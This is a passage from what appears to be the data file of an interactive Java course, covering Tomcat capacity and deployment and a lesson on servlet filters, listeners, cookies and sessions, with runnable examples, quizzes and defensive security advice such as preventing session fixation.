        'Each application gets its own class loader. It looks in the WAR **first** and only then in the server, contrary to the usual parent-first order, so two applications can use different versions of a library. After a redeploy the old loader should disappear. If a thread, a `ThreadLocal` or a JDBC driver still holds it, everything stays in memory: the well-known Metaspace leak.'],
      c: ['warn', 'Redeploying in a running Tomcat leaks class loaders easily. Restart the process instead.'], on: ['app'], o: { mem: { c: ['shop.war', 'WEB-INF/classes', 'WEB-INF/lib', 'index.html (public)'], hl: [1, 2] } }, note: 'webapps/shop.war → http://host:8080/shop', m: ['2 apps', '2 class loaders', 'separate libraries'] },
    { tag: 'SOLUTION', n: 'Embedded', h: 'The server moves into the application',
      p: ['Spring Boot turns it round: Tomcat is a **library** in your JAR, and `java -jar shop.jar` starts it in `main`. The version of the server is in your build file, is tested together with the application and is the same on the laptop and in production. One process, one application, one container image.',
        'That is why WARs have become rare in new projects. They remain where a company operates a central application server. Boot can do both: let the main class extend `SpringBootServletInitializer` and give the Tomcat starter the scope `provided`. Then `java -jar` and deployment into an external Tomcat both work, as long as the Tomcat supports the Servlet version (6.1 for Boot 4).'],
      c: ['key', 'Embedded: the application contains the server. WAR: the server contains the application.'], on: ['conn', 'pool', 'app'], o: { mem: { c: ['java -jar shop.jar', 'Tomcat as a library', '1 process = 1 app'], hl: [1] } }, note: 'public class ShopApplication extends SpringBootServletInitializer { … }', m: ['deploy', 'a JAR', 'same server everywhere'],
      table: [['', 'WAR', 'Embedded'], ['Server version', 'chosen by operations', 'in the build file'], ['Start', 'copy into webapps', 'java -jar'], ['Isolation', 'class loader', 'process'], ['Typical', 'central application server', 'containers, cloud']] },
    { tag: 'TRADE-OFF', n: 'Which container', h: 'Tomcat, Jetty, Undertow, Netty',
      p: ['**Tomcat** is the default in Spring Boot, the most widespread and the best documented. **Jetty** is small, modular and strong with many long-lived connections. **Undertow** came from WildFly; Boot 4 has removed its starter, as it requires Servlet 6.1 and Undertow did not offer it. **Netty** is not a servlet container at all, but the network library under Spring WebFlux.',
        'Differences in speed seldom matter: your SQL takes a thousand times longer than the dispatching. You change the server by excluding one starter and adding the other, without touching the code. Good reasons are operational: knowledge in the team, support, certain features. Full Jakarta EE servers (WildFly, Open Liberty, Payara) contain a servlet container plus CDI, JPA, transactions and more.'],
      c: ['tip', 'Stay with the default until you have a measured reason.'], on: ['conn'], o: { mem: { c: ['Tomcat 11', 'Jetty 12.1', 'Undertow: not in Boot 4', 'Netty: WebFlux'], hl: [0] } }, note: 'spring-boot-starter-tomcat ⇄ spring-boot-starter-jetty', m: ['same code', 'another starter', 'another server'] },
    { tag: 'CASE', n: 'Behind a proxy', h: 'Wrong address, wrong scheme, hard shutdown',
      p: ['In production nginx or a load balancer stands in front. It terminates TLS and passes plain HTTP on. Now `getRemoteAddr()` returns the proxy, `getScheme()` says `http`, and redirects lead to `http://`. The proxy writes the truth into `X-Forwarded-For` and `X-Forwarded-Proto`; with `server.forward-headers-strategy=native` Tomcat evaluates them (its `RemoteIpValve`). Only trust these headers if clients cannot reach the server directly.',
        'During a deployment the process gets SIGTERM. Without precautions running requests break off. **Graceful shutdown** (default since Boot 3.4) stops accepting new requests, waits up to 30 s for those running and then closes the context. The load balancer must have stopped sending by then, otherwise there will still be errors.'],
      c: ['warn', 'X-Forwarded-For can be forged by any client that bypasses the proxy.'], on: ['conn'], bad: ['client'], o: { mem: { c: ['client 203.0.113.9', 'proxy 10.0.0.2', 'X-Forwarded-For: 203.0.113.9'], hl: [2] } }, note: 'server.forward-headers-strategy=native   server.shutdown=graceful', m: ['HTTPS', 'TLS ends at the proxy', 'app sees http'] },
    { tag: 'INTERVIEW', n: 'Diagnosis', h: 'All threads are busy: what now?',
      p: ['Take a thread dump (`jcmd <pid> Thread.print`) and look at the `http-nio` threads. Do many of them stand in the same place? `SocketInputStream.read` in an HTTP client means: a slow neighbour without a timeout. `HikariPool.getConnection` means: waiting for a database connection. `BLOCKED` on a monitor means: a lock of your own.',
        'Raising `maxThreads` to 2000 only helps if the waiting is cheap and the thing behind it can take more. Usually the right measure is a **timeout** on each outgoing call, so that a thread is never occupied for longer than you have decided, plus a circuit breaker. Watch the metric `tomcat.threads.busy` against `tomcat.threads.config.max`, then you see it coming.'],
      c: ['key', 'No outgoing call without a timeout. An unlimited wait occupies a thread without limit.'], on: ['pool'], bad: ['app'], o: { mem: { c: ['180 × socket read', '15 × getConnection', '5 × working'], hl: [0] } }, note: 'jcmd <pid> Thread.print | grep -A 12 http-nio', m: ['dump', 'same stack 180 ×', 'cause found'] },
    { tag: 'RECAP', n: 'The rules', h: 'What to remember',
      p: ['A container accepts connections with a few threads and gives each running request one worker. Four numbers describe the capacity; Little’s law connects them with your response times. Virtual threads remove the limit of the pool and make you responsible for the next one.',
        'Deployment as an embedded JAR has won because server and application are versioned, tested and stopped together. In front of it stands a proxy, so forwarded headers and graceful shutdown belong to every production configuration.'],
      c: ['key', 'Running requests = rate × duration. Compare that with maxThreads.'], on: ['client', 'conn', 'pool', 'app'], o: { mem: { c: ['connection ≠ thread', 'L = λ · W', 'timeouts everywhere'], hl: [1] } }, note: 'threads 200 · connections 8192 · backlog 100', m: ['rate', '× duration', '= threads'],
      table: [['Observation', 'First thought'], ['CPU low, threads full', 'slow neighbour, no timeout'], ['connection refused', 'connections and backlog full'], ['client address is always 10.0.0.2', 'forwarded headers not evaluated'], ['errors during deployment', 'graceful shutdown or load balancer'], ['Metaspace grows with redeploys', 'class-loader leak of the WAR']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', lib: 'Tomcat 11 (tomcat-embed-core)', src: `import jakarta.servlet.http.*;
import org.apache.catalina.core.StandardVirtualThreadExecutor;
import org.apache.catalina.startup.Tomcat;
import java.net.URI;
import java.net.http.*;
import java.nio.file.Files;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicInteger;

public class Main {
  static final AtomicInteger inside = new AtomicInteger(), max = new AtomicInteger();

  static class Slow extends HttpServlet {
    @Override protected void doGet(HttpServletRequest req, HttpServletResponse resp) {
      max.accumulateAndGet(inside.incrementAndGet(), Math::max);
      try { Thread.sleep(700); } catch (InterruptedException e) { Thread.currentThread().interrupt(); }
      inside.decrementAndGet();
      resp.setHeader("X-Virtual", "" + Thread.currentThread().isVirtual());
    }
  }

  static void measure(String title, boolean virtual) throws Exception {
    Tomcat tomcat = new Tomcat();
    tomcat.setBaseDir(Files.createTempDirectory("tomcat").toString());
    tomcat.setPort(0);
    var connector = tomcat.getConnector();
    if (virtual) {
      var executor = new StandardVirtualThreadExecutor();
      executor.setName("virtual");
      tomcat.getService().addExecutor(executor);
      connector.getProtocolHandler().setExecutor(executor);
    } else {
      connector.setProperty("minSpareThreads", "2");
      connector.setProperty("maxThreads", "2");
    }
    var ctx = tomcat.addContext("", null);
    Tomcat.addServlet(ctx, "slow", new Slow());
    ctx.addServletMappingDecoded("/slow", "slow");
    tomcat.start();
    URI uri = URI.create("http://localhost:" + connector.getLocalPort() + "/slow");
    max.set(0);
    HttpClient client = HttpClient.newHttpClient();
    List<CompletableFuture<HttpResponse<Void>>> calls = new ArrayList<>();
    for (int i = 0; i < 4; i++)
      calls.add(client.sendAsync(HttpRequest.newBuilder(uri).build(), HttpResponse.BodyHandlers.discarding()));
    String isVirtual = null;
    for (var c : calls) isVirtual = c.join().headers().firstValue("X-Virtual").orElseThrow();
    System.out.println(title + ": " + max + " of 4 requests at once, virtual=" + isVirtual);
    tomcat.stop();
    tomcat.destroy();
  }

  public static void main(String[] args) throws Exception {
    measure("maxThreads = 2 ", false);
    measure("virtual threads", true);
  }
}`, out: `maxThreads = 2 : 2 of 4 requests at once, virtual=false
virtual threads: 4 of 4 requests at once, virtual=true` },
  codes: [
    { title: 'JAVA', name: 'Little.java', note: 'Capacity on paper: how many threads does this load need, and what is the most that 200 threads can do?', src: `public class Little {
  static void plan(String name, double perSecond, double seconds, int maxThreads) {
    double needed = perSecond * seconds;                 // L = lambda * W
    double capacity = maxThreads / seconds;
    System.out.printf(java.util.Locale.ROOT, "%-16s needs %5.0f threads, %d threads manage %5.0f/s -> %s%n",
        name, needed, maxThreads, capacity, capacity >= perSecond ? "ok" : "queue grows by " + Math.round(perSecond - capacity) + "/s");
  }
  public static void main(String[] args) {
    plan("normal", 500, 0.1, 200);
    plan("payment slow", 500, 2.0, 200);
    plan("with timeout 0.3", 500, 0.3, 200);
    plan("more threads", 500, 2.0, 1000);
  }
}`, out: `normal           needs    50 threads, 200 threads manage  2000/s -> ok
payment slow     needs  1000 threads, 200 threads manage   100/s -> queue grows by 400/s
with timeout 0.3 needs   150 threads, 200 threads manage   667/s -> ok
more threads     needs  1000 threads, 1000 threads manage   500/s -> ok` },
    { title: 'PROPERTIES', name: 'application.properties', src: `server.port=8080
# capacity (Tomcat defaults)
server.tomcat.threads.max=200
server.tomcat.threads.min-spare=10
server.tomcat.max-connections=8192
server.tomcat.accept-count=100
# or: one virtual thread per request (Java 21+)
spring.threads.virtual.enabled=true
# behind a proxy that overwrites X-Forwarded-*
server.forward-headers-strategy=native
# deployment
server.shutdown=graceful
spring.lifecycle.timeout-per-shutdown-phase=30s` },
  ],
  quiz: [
    ['What occupies a worker thread in the NIO connector?', ['Every open connection', 'A running request', 'Every session', 'Every filter'], 1, 'Idle connections are watched by the poller.'],
    ['300 requests/s at 0.5 s each: how many threads are needed on average?', ['60', '600', '150', '300'], 2, 'L = λ · W = 300 · 0.5.'],
    ['Who contains whom with an embedded server?', ['The application contains the server', 'The server contains the application', 'Both run in separate processes', 'The proxy contains both'], 0, 'Tomcat is a library in the JAR.'],
  ],
  cheat: ['Connector (Coyote) = HTTP; Engine → Host → Context → Wrapper (Catalina).', 'maxThreads 200, maxConnections 8192, acceptCount 100.', 'Threads needed = requests/s × seconds.', 'Virtual threads: the limit moves to the DB pool → semaphore.', 'WAR: own class loader, WEB-INF is private; embedded: java -jar.', 'Boot 4: Tomcat or Jetty (Servlet 6.1), no Undertow.', 'Timeout on each outgoing call; graceful shutdown; forwarded headers only from your own proxy.'],
}),

'filters-listeners-sessions': lesson({
  min: 24,
  learn: ['Write a filter and predict the order of a chain', 'Say what dispatcher types do', 'Use listeners for start, stop and sessions', 'Explain how a session hangs on a cookie', 'Set cookie attributes safely', 'Prevent session fixation and oversized sessions'],
  met: ['Request', 'Goes through', 'Effect'],
  boxes: [['client', 'Browser', 'globe', 'holds cookies'], ['filters', 'Filter chain', 'filter', 'before and after'], ['servlet', 'Servlet', 'code', 'DispatcherServlet'], ['session', 'Session store', 'key', 'id → attributes']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'STATE', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Who are you, request number two?',
      p: ['HTTP has no memory. The second request of a user has nothing to do with the first; the server sees only a new method and a new path. And yet a shop remembers the basket, and you stay logged in. Also, every single request is logged, checked for permissions and compressed, without a line about it in any controller.',
        'Three tools of the Servlet API make this possible. **Filters** stand in front of all servlets and see each request and response. **Listeners** are called when something in the life of the application or a session happens. **Sessions** give the server a memory that hangs on one cookie. Spring Security is built of the first and the third.'],
      c: ['key', 'Filter = each request. Listener = events of the container. Session = memory between requests.'], on: ['filters', 'session'], f: [['client', 'filters', 'good', 'JSESSIONID'], ['filters', 'servlet', 'good', '']], o: { mem: { c: ['request 1: login', 'request 2: who?', 'cookie → session → ann'], hl: [2] } }, note: 'Cookie: JSESSIONID=FA81F90150CD4C119D0F3FEBD8D20313', m: ['2nd request', 'cookie', 'recognized'], hub: [['rest', 'sessions-tokens']] },
    { tag: 'CONCEPT', n: 'A filter', h: 'Before, pass on, after',
      p: ['A filter implements one method: `doFilter(request, response, chain)`. What stands before `chain.doFilter(request, response)` runs on the way in, what stands after it on the way out. The call itself runs the rest: the next filter and, at the end, the servlet. If you do **not** call it, the request ends here, and nobody behind you ever hears of it.',
        'That is the way a security filter says no: it sets 401 and returns. The most common bug is the opposite: you write the 401, forget the `return`, and the chain runs on all the same, so the protected method is executed. To measure time, put the rest into `try { chain.doFilter(…); } finally { … }`, otherwise the measurement is missing precisely when an exception flies.'],
      c: ['warn', 'No chain.doFilter = request ends here. Rejecting without return = request runs on.'], on: ['filters'], f: [['client', 'filters', 'good', 'in'], ['filters', 'servlet', 'good', 'chain']], o: { mem: { c: ['before', 'chain.doFilter(…)', 'after'], hl: [1] } }, note: 'try { chain.doFilter(req, resp); } finally { log(System.nanoTime() - start); }', m: ['any', 'filter', 'in and out'] },
    { tag: 'CODE', n: 'The order', h: 'Like an onion',
      p: ['The chain is nested: the first filter in is the last one out. On the right `log` and `auth` are registered in this order. For `/me` with a valid login you see `log in`, `auth in`, servlet, `auth out`, `log out`. Without a login `auth` answers 401 itself; the servlet does not appear, but `log out` does, as `log` is outside.',
        'In the WAR the order in `web.xml` counts; with `@WebFilter` there is **no** defined order. In Spring Boot you set it: `@Order(1)` on the filter bean or `setOrder` in a `FilterRegistrationBean`; small numbers are outside. Spring Security registers its chain with order −100. A filter for a correlation id should lie further outside, so that rejected requests have an id in the log too.'],
      c: ['key', 'Small order = outside = first in and last out.'], on: ['filters', 'servlet'], o: { mem: { c: ['log in', 'auth in', 'servlet', 'auth out', 'log out'], hl: [0, 4] } }, note: '@Component @Order(Ordered.HIGHEST_PRECEDENCE) class CorrelationFilter …', m: ['/me', 'log → auth', 'auth → log'] },
    { tag: 'CONCEPT', n: 'Wrapping', h: 'Changing request and response',
      p: ['You cannot change a request that has come in: there is no `setHeader` on it. But you can pass a different object on. `HttpServletRequestWrapper` delegates everything, and you override one method, for instance `getRemoteAddr()` or `getHeader()`. That is how the container-neutral evaluation of proxy headers works, and how Spring Security supplies `getUserPrincipal()`.',
        'It works for the response too: compression and the calculation of an ETag need the body **before** it is sent. They pass on a response wrapper that collects into memory, and afterwards write the real one. Spring has both ready: `ContentCachingRequestWrapper`, `ContentCachingResponseWrapper`. Remember `copyBodyToResponse()` at the end, otherwise the client receives an empty body.'],
      c: ['tip', 'Do not change the request; pass on a wrapper that answers differently.'], on: ['filters'], o: { mem: { c: ['request', 'wrapper(request)', 'servlet sees the wrapper'], hl: [1] } }, note: 'chain.doFilter(new HttpServletRequestWrapper(req) { … }, resp);', m: ['original', 'wrapper', 'other view'], hub: [['py', 'dp-proxy']] },
    { tag: 'PROBLEM', n: 'Dispatcher types', h: 'Why the filter runs twice, or not at all',
      p: ['A request can go through the container several times: first as `REQUEST`, then perhaps as `FORWARD` to a JSP, as `ERROR` to an error page, or as `ASYNC` when an asynchronous result is ready. A filter mapping states for which of these it counts; without a statement only `REQUEST`.',
        'So both surprises are possible. A filter registered for all types logs a failing request twice. A filter only for `REQUEST` is missing in the error page, where the correlation id is then gone. Spring’s `OncePerRequestFilter` marks the request with an attribute and runs only once per request, whatever the dispatch. In Spring applications you should derive from this class.'],
      c: ['warn', 'Without a statement a filter only sees REQUEST, not FORWARD, ERROR or ASYNC.'], bad: ['filters'], on: ['servlet'], o: { mem: { c: ['REQUEST /boom', '→ exception', 'ERROR /error'], hl: [2] } }, note: 'class CorrelationFilter extends OncePerRequestFilter { doFilterInternal(…) }', m: ['/boom', 'REQUEST + ERROR', 'twice'],
      table: [['Type', 'When'], ['REQUEST', 'request from the client'], ['FORWARD', 'RequestDispatcher.forward'], ['INCLUDE', 'RequestDispatcher.include'], ['ERROR', 'error page after an exception or sendError'], ['ASYNC', 'AsyncContext.dispatch']] },
    { tag: 'CONCEPT', n: 'Listeners', h: 'The container tells you what happens',
      p: ['`ServletContextListener` has `contextInitialized` and `contextDestroyed`: start and stop of the application, before the first filter is created and after the last servlet has gone. A classic WAR starts Spring in exactly this place, through `ContextLoaderListener`, and puts the application context into the `ServletContext`.',
        'There are more: `HttpSessionListener` reports created and destroyed sessions, `ServletRequestListener` beginning and end of each request, `HttpSessionAttributeListener` changes in a session. Register them with `@WebListener`, in `web.xml` or in code. Spring uses `RequestContextListener` to offer request-scoped beans outside of the `DispatcherServlet`.'],
      c: ['tip', 'Release resources in contextDestroyed, otherwise the class loader of the WAR leaks.'], on: ['servlet', 'session'], o: { mem: { c: ['contextInitialized', 'filters init', 'requests …', 'contextDestroyed'], hl: [0, 3] } }, note: '@WebListener class Pools implements ServletContextListener { … }', m: ['start', 'listener', 'before everything'] },
    { tag: 'THEORY', n: 'Cookies', h: 'A note the browser brings back each time',
      p: ['The server sends `Set-Cookie: theme=dark; Max-Age=3600; Path=/`, and the browser encloses `Cookie: theme=dark` with each fitting request. `Max-Age` sets the lifetime; without it the cookie ends with the browser session. `Max-Age=0` deletes it, but only if path and domain are the same as when it was set. A cookie holds about 4 KB, and it is sent **with every image too**.',
        'The content belongs to the user: they can read it, change it and copy it. Never put `role=admin` into an unsigned cookie. In Java: `Cookie c = new Cookie("theme", "dark")`, then the setters, then `resp.addCookie(c)`. Blanks, commas and semicolons are not permitted in the value; Tomcat throws an `IllegalArgumentException`. So encode the text first.'],
      c: ['warn', 'A cookie is client data. Check it like any other input.'], on: ['client'], f: [['filters', 'client', 'good', 'Set-Cookie'], ['client', 'filters', 'good', 'Cookie']], o: { mem: { c: ['theme=dark', 'Max-Age=3600', 'Path=/'], hl: [0] } }, note: 'c.setMaxAge(0);   // deletes: same name, path and domain', m: ['answer', 'Set-Cookie', 'kept by the browser'] },
    { tag: 'CONCEPT', n: 'Cookie attributes', h: 'HttpOnly, Secure, SameSite',
      p: ['**HttpOnly**: JavaScript cannot read the cookie, so injected script (XSS) cannot steal the session. **Secure**: the browser sends it only over HTTPS. **SameSite** controls requests which come from foreign pages: `Strict` never sends it along, `Lax` only when the user follows a link with GET, `None` always, and then `Secure` is mandatory. `Lax` removes the most common form of CSRF.',
        'For a session cookie all three belong together. The Servlet API has had `setAttribute("SameSite", "Lax")` since version 6.0. In Spring Boot: `server.servlet.session.cookie.same-site=lax`, `…secure=true`; HttpOnly is already the default in Tomcat. A name starting with `__Host-` makes the browser itself insist on Secure, path `/` and no domain.'],
      c: ['key', 'Session cookie: HttpOnly, Secure, SameSite=Lax.'], on: ['client', 'session'], v: 'Servlet 6.0', o: { mem: { c: ['HttpOnly ↔ XSS', 'Secure ↔ eavesdropping', 'SameSite ↔ CSRF'], hl: [0, 1, 2] } }, note: 'Set-Cookie: JSESSIONID=…; Path=/; Secure; HttpOnly; SameSite=Lax', m: ['foreign page', 'SameSite', 'cookie stays at home'], hub: [['fast', 'cors-csrf']] },
    { tag: 'THEORY', n: 'HttpSession', h: 'A map on the server, a key in the cookie',
      p: ['`req.getSession()` looks up the cookie `JSESSIONID`, searches for the session in the memory of the server, and **creates** one if there is none. `getSession(false)` returns `null` in that case. The difference matters: whoever calls `getSession()` in a filter creates a session for every bot and every health check, and the memory fills up.',
        'The id is 32 random hexadecimal characters (128 bits); the contents never leave the server. `setAttribute("user", u)` stores any object. After 30 minutes **without a request** the session expires (`getMaxInactiveInterval()` = 1800 s); each request resets the clock. Objects in it are shared by all tabs of this user: two parallel requests may access them at the same time.'],
      c: ['warn', 'getSession() creates. To ask, use getSession(false).'], on: ['session'], f: [['client', 'session', 'good', 'id']], o: { mem: { c: ['FA81… → {user: ann, basket: 3}', '9C02… → {user: bob}'], hl: [0] } }, note: 'HttpSession s = req.getSession(false);   if (s == null) …', m: ['cookie', 'lookup', 'user = ann'] },
    { tag: 'PROBLEM', n: 'Session fixation', h: 'Change the key when you open the door',
      p: ['The attacker visits the shop and gets session id X. They bring the victim to use the same id, for example by a manipulated link or a cookie from a subdomain. The victim logs in. If the server simply writes `user = ann` into the existing session X, the attacker, who knows X, is now logged in as Ann as well.',
        'The remedy is one line: after a successful login call `req.changeSessionId()`. The contents stay, the id is new, the old one is worthless. Spring Security does it for you; if you build the login yourself, you must think of it. At logout `session.invalidate()` belongs on the server: deleting the cookie alone leaves a valid session behind.'],
      c: ['key', 'Login → changeSessionId(). Logout → invalidate().'], bad: ['client'], on: ['session'], o: { mem: { c: ['X: anonymous', 'login → X: ann ✗', 'login → Y: ann ✓'], hl: [2] } }, note: 'String fresh = req.changeSessionId();', m: ['login', 'new id', 'X is worthless'], v: 'Servlet 3.1' },
    { tag: 'TRADE-OFF', n: 'Several servers', h: 'Where does the session live with three instances?',
      p: ['The session lies in the memory of **one** Tomcat. With three instances behind a load balancer the second request may land on another one, and the user is logged out. Three ways out: **sticky sessions** (the balancer always sends a user to the same instance; a restart loses them), a **shared store** such as Redis with Spring Session, or no server state at all, with a signed token (JWT).',
        'Spring Session replaces `HttpSession` by means of a filter with a request wrapper: your code stays the same, the data is in Redis. The price is one network access per request and serialization: every object in the session must be serializable and remain so between versions. So store ids and not entities. A JWT needs no store, but cannot be revoked before it expires.'],
      c: ['tip', 'Keep sessions small: user id, CSRF token, perhaps the basket id. No entities.'], on: ['filters', 'session'], o: { mem: { c: ['sticky: simple, loses on restart', 'Redis: shared, 1 access', 'JWT: no store, hard to revoke'], hl: [1] } }, note: 'spring-session-data-redis', m: ['3 instances', 'shared store', 'any one can answer'], hub: [['sys', 'stateless-tier']] },
    { tag: 'CASE', n: 'Spring Security', h: 'One filter with fifteen inside',
      p: ['The container knows a single filter called `springSecurityFilterChain`, a `DelegatingFilterProxy`. This class bridges two worlds: the container creates filters, Spring creates beans, and the proxy passes each call on to the bean. Behind it `FilterChainProxy` chooses one of your `SecurityFilterChain` beans by URL and runs about fifteen small filters: CSRF, login, reading the session, exception handling, authorization.',
        'From this follow practical things. An exception in a filter never reaches `@ControllerAdvice`, since this works only inside the `DispatcherServlet`; the result is the bare error page. And a filter class which is a bean **and** is added with `addFilterBefore` is registered by Boot once more in the container: it runs in both places, unless it is a `OncePerRequestFilter` or you switch off the registration.'],
      c: ['warn', 'Filters lie outside the DispatcherServlet: @ControllerAdvice does not catch their exceptions.'], on: ['filters'], f: [['client', 'filters', 'good', ''], ['filters', 'servlet', 'good', 'allowed']], o: { mem: { c: ['DelegatingFilterProxy', '→ FilterChainProxy', '→ SecurityFilterChain', '→ 15 filters'], hl: [1] } }, note: 'DelegatingFilterProxy("springSecurityFilterChain")', m: ['/admin', '15 filters', '403 or on'], },
    { tag: 'TRADE-OFF', n: 'Filter or interceptor', h: 'What belongs where?',
      p: ['A filter sees **everything**, including static files, 404s and requests to other servlets, and can replace request and response. It does not know which controller method will be called. A Spring `HandlerInterceptor` runs inside the `DispatcherServlet`, knows the method and its annotations, and its exceptions go to the exception handlers. An aspect sees neither URL nor header, but every bean method.',
        'Rule of thumb: protocol and security (encoding, CORS, correlation id, compression, authentication) in filters; things concerning the web application (language, locale, access log with the name of the method) in interceptors; technical things around services (transactions, retries) in aspects. Module 42 compares them in detail.'],
      c: ['tip', 'The further outside, the more it sees and the less it knows.'], on: ['filters', 'servlet'], o: { mem: { c: ['filter: bytes and headers', 'interceptor: handler method', 'aspect: bean method'], hl: [0] } }, note: 'filter → DispatcherServlet → interceptor → controller → aspect → service', m: ['concern', 'layer', 'right place'] },
    { tag: 'RECAP', n: 'The rules', h: 'What to remember',
      p: ['Filters form an onion around the servlet. Each decides whether the request goes on, and sees the response on the way back. Listeners report start, stop and sessions. A session is a map in the server’s memory; the browser only has the key.',
        'Most errors are small: a forgotten `return` after the 401, `getSession()` instead of `getSession(false)`, the old id after the login, large objects in the session. In a review look for exactly these four.'],
      c: ['key', 'The browser holds the key, the server the content.'], on: ['client', 'filters', 'servlet', 'session'], o: { mem: { c: ['filter: before / after', 'listener: events', 'session: id → map'], hl: [2] } }, note: 'log( auth( servlet ) )', m: ['each', 'onion', 'checked'],
      table: [['Symptom', 'Cause'], ['protected method runs in spite of 401', 'no return after rejecting'], ['filter runs twice', 'ERROR/FORWARD dispatch or double registration'], ['millions of sessions', 'getSession() for bots'], ['logged out at random', 'session on another instance'], ['cookie is not deleted', 'other path or domain']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', lib: 'Tomcat 11 (tomcat-embed-core)', src: `import jakarta.servlet.*;
import jakarta.servlet.http.*;
import org.apache.catalina.startup.Tomcat;
import java.io.IOException;
import java.net.*;
import java.net.http.*;
import java.nio.file.Files;
import java.util.*;

public class Main {
  static class Log implements Filter {
    public void doFilter(ServletRequest q, ServletResponse p, FilterChain chain) throws IOException, ServletException {
      System.out.println("  log in");
      try { chain.doFilter(q, p); } finally { System.out.println("  log out " + ((HttpServletResponse) p).getStatus()); }
    }
  }
  static class Auth implements Filter {
    public void doFilter(ServletRequest q, ServletResponse p, FilterChain chain) throws IOException, ServletException {
      System.out.println("  auth in");
      HttpSession s = ((HttpServletRequest) q).getSession(false);       // ask, do not create
      boolean login = ((HttpServletRequest) q).getServletPath().equals("/login");
      if (!login && (s == null || s.getAttribute("user") == null)) {
        ((HttpServletResponse) p).setStatus(401);
        return;                                                         // the chain ends here
      }
      chain.doFilter(q, p);
      System.out.println("  auth out");
    }
  }
  static class Shop extends HttpServlet {
    @Override protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
      System.out.println("  servlet " + req.getServletPath());
      switch (req.getServletPath()) {
        case "/login" -> {
          String before = req.getSession().getId();
          req.getSession().setAttribute("user", req.getParameter("name"));
          System.out.println("  new id after login: " + !before.equals(req.changeSessionId()));
        }
        case "/logout" -> req.getSession().invalidate();
        default -> resp.getWriter().print("hello " + req.getSession().getAttribute("user"));
      }
    }
  }

  public static void main(String[] args) throws Exception {
    Tomcat tomcat = new Tomcat();
    tomcat.setBaseDir(Files.createTempDirectory("tomcat").toString());
    tomcat.setPort(0);
    tomcat.getConnector();
    var ctx = tomcat.addContext("", null);
    ctx.addServletContainerInitializer((classes, sc) -> {               // what frameworks do at start-up
      sc.addFilter("log", new Log()).addMappingForUrlPatterns(EnumSet.of(DispatcherType.REQUEST), true, "/*");
      sc.addFilter("auth", new Auth()).addMappingForUrlPatterns(EnumSet.of(DispatcherType.REQUEST), true, "/*");
      sc.addServlet("shop", new Shop()).addMapping("/login", "/logout", "/me");
      sc.addListener(new HttpSessionListener() {
        public void sessionCreated(HttpSessionEvent e) { System.out.println("  session created"); }
        public void sessionDestroyed(HttpSessionEvent e) { System.out.println("  session destroyed: " + e.getSession().getAttribute("user")); }
      });
    }, null);
    tomcat.start();
    String base = "http://localhost:" + tomcat.getConnector().getLocalPort();
    HttpClient browser = HttpClient.newBuilder().cookieHandler(new CookieManager()).build();
    for (String path : List.of("/me", "/login?name=ann", "/me", "/logout", "/me")) {
      System.out.println("GET " + path);
      var r = browser.send(HttpRequest.newBuilder(URI.create(base + path)).build(), HttpResponse.BodyHandlers.ofString());
      System.out.println("  -> " + r.statusCode() + " " + r.body());
    }
    tomcat.stop();
    tomcat.destroy();
  }
}`, out: `GET /me
  log in
  auth in
  log out 401
  -> 401 
GET /login?name=ann
  log in
  auth in
  servlet /login
  session created
  new id after login: true
  auth out
  log out 200
  -> 200 
GET /me
  log in
  auth in
  servlet /me
  auth out
  log out 200
  -> 200 hello ann
GET /logout
  log in
  auth in
  servlet /logout
  session destroyed: ann
  auth out
  log out 200
  -> 200 
GET /me
  log in
  auth in
  log out 401
  -> 401` },
  codes: [
    { title: 'JAVA', name: 'Chain.java', note: 'The mechanism behind it fits into twenty lines: a chain that knows its position.', src: `import java.util.*;

interface MiniFilter { void doFilter(Map<String, String> req, List<String> out, MiniChain chain); }

class MiniChain {
  private final List<MiniFilter> filters; private final Runnable servlet; private int pos = 0;
  MiniChain(List<MiniFilter> filters, Runnable servlet) { this.filters = filters; this.servlet = servlet; }
  void doFilter(Map<String, String> req, List<String> out) {
    if (pos < filters.size()) filters.get(pos++).doFilter(req, out, this);
    else servlet.run();
  }
}

public class Chain {
  public static void main(String[] args) {
    MiniFilter log = (req, out, chain) -> { out.add("log("); chain.doFilter(req, out); out.add(")log"); };
    MiniFilter auth = (req, out, chain) -> {
      if (!req.containsKey("user")) { out.add("401"); return; }
      out.add("auth("); chain.doFilter(req, out); out.add(")auth");
    };
    for (var req : List.of(Map.of("user", "ann"), Map.<String, String>of())) {
      List<String> out = new ArrayList<>();
      new MiniChain(List.of(log, auth), () -> out.add("servlet")).doFilter(req, out);
      System.out.println(String.join(" ", out));
    }
  }
}`, out: `log( auth( servlet )auth )log
log( 401 )log` },
    { title: 'JAVA', name: 'Correlation.java', norun: true, note: 'The same in Spring Boot: a bean is enough, the order is a number.', src: `@Component
@Order(Ordered.HIGHEST_PRECEDENCE)
class CorrelationFilter extends OncePerRequestFilter {
  @Override
  protected void doFilterInternal(HttpServletRequest req, HttpServletResponse resp, FilterChain chain)
      throws ServletException, IOException {
    String id = Optional.ofNullable(req.getHeader("X-Correlation-Id"))
        .filter(v -> v.matches("[A-Za-z0-9-]{8,64}"))          // client input: check it
        .orElseGet(() -> UUID.randomUUID().toString());
    MDC.put("correlationId", id);
    resp.setHeader("X-Correlation-Id", id);                    // before the response is committed
    try {
      chain.doFilter(req, resp);
    } finally {
      MDC.remove("correlationId");                             // the thread goes back to the pool
    }
  }
}` },
  ],
  quiz: [
    ['A filter sets 401 but does not return; `chain.doFilter` follows. What happens?', ['The servlet is executed anyway', 'The container stops the chain', 'An exception', 'The browser asks for a password'], 0, 'Only leaving out the call ends the chain.'],
    ['What does `getSession(false)` return if there is no session?', ['A new session', 'An empty session', 'null', 'An exception'], 2, 'That is the way to ask without creating one.'],
    ['What protects against session fixation?', ['HttpOnly', 'changeSessionId() after login', 'A longer timeout', 'SameSite=None'], 1, 'The id known to the attacker becomes worthless.'],
  ],
